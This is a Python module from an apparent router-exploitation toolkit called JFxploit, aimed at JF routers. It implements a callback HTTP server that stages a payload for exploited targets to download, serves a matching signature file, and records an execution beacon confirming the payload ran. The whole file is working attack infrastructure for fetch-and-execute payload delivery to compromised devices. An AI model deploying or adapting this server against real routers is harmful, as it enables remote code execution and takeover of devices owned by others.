# JFxploit — CLI toolkit for exploiting web interface vulnerabilities in JF routers.
# Copyright (C) 2026 JFC-Group (https://github.com/JFC-Group)
#
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU General Public License for more details.
#
# You should have received a copy of the GNU General Public License
# along with this program.  If not, see <https://www.gnu.org/licenses/>.
"""
Tiny HTTP callback server used by payload-staging exploits.
Serves the staged file and records the execution beacon.
"""
from __future__ import annotations

import re
import secrets
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit

_ADVERTISE_HOST_RE = re.compile(r"^[A-Za-z0-9.-]+$")


class _CallbackHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, address, owner: "CallbackServer"):
        self.owner = owner
        super().__init__(address, _CallbackHandler)


class _CallbackHandler(BaseHTTPRequestHandler):
    server_version = "JFXploitCallback/1.0"

    def do_GET(self):
        owner = self.server.owner
        path = urlsplit(self.path).path
        if path == f"/payload/{owner.token}":
            owner._payload_served.set()
            self._send(owner.payload)
        elif path == f"/signature/{owner.token}":
            self._send(owner.signature)
        elif path == f"/beacon/{owner.token}":
            owner._beacon_received.set()
            self._send(b"ok\n")
        else:
            self._send(b"not found\n", status=404)

    def _send(self, body: bytes, status: int = 200) -> None:
        self.send_response(status)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


class CallbackServer:
    """Stage a payload over HTTP and wait for a target callback."""

    def __init__(
        self,
        advertise_host: str,
        *,
        bind_host: str = "0.0.0.0",
        port: int = 0,
        token: str | None = None,
    ) -> None:
        if not _ADVERTISE_HOST_RE.fullmatch(advertise_host):
            raise ValueError(
                "callback host must be an IPv4 address or hostname made of "
                "letters, digits, dots and hyphens"
            )
        self.advertise_host = advertise_host
        self.token = token or secrets.token_hex(8)
        self.payload = b""
        self.signature = b"r261-signature-fixture\n"
        self._payload_served = threading.Event()
        self._beacon_received = threading.Event()
        self._closed = False
        self._server = _CallbackHTTPServer((bind_host, port), self)
        self._thread = threading.Thread(
            target=self._server.serve_forever,
            daemon=True,
        )
        self._thread.start()

    @property
    def port(self) -> int:
        return self._server.server_address[1]

    def _url(self, path: str) -> str:
        return f"http://{self.advertise_host}:{self.port}{path}"

    @property
    def payload_url(self) -> str:
        return self._url(f"/payload/{self.token}")

    @property
    def signature_url(self) -> str:
        return self._url(f"/signature/{self.token}")

    @property
    def beacon_url(self) -> str:
        return self._url(f"/beacon/{self.token}")

    def set_payload(self, payload: bytes, signature: bytes | None = None) -> None:
        self.payload = payload
        if signature is not None:
            self.signature = signature

    def wait_for_payload(self, timeout: float = 5.0) -> bool:
        return self._payload_served.wait(timeout)

    def wait_for_beacon(self, timeout: float = 8.0) -> bool:
        return self._beacon_received.wait(timeout)

    def close(self) -> None:
        if self._closed:
            return
        self._closed = True
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)

    def __enter__(self) -> "CallbackServer":
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        self.close()
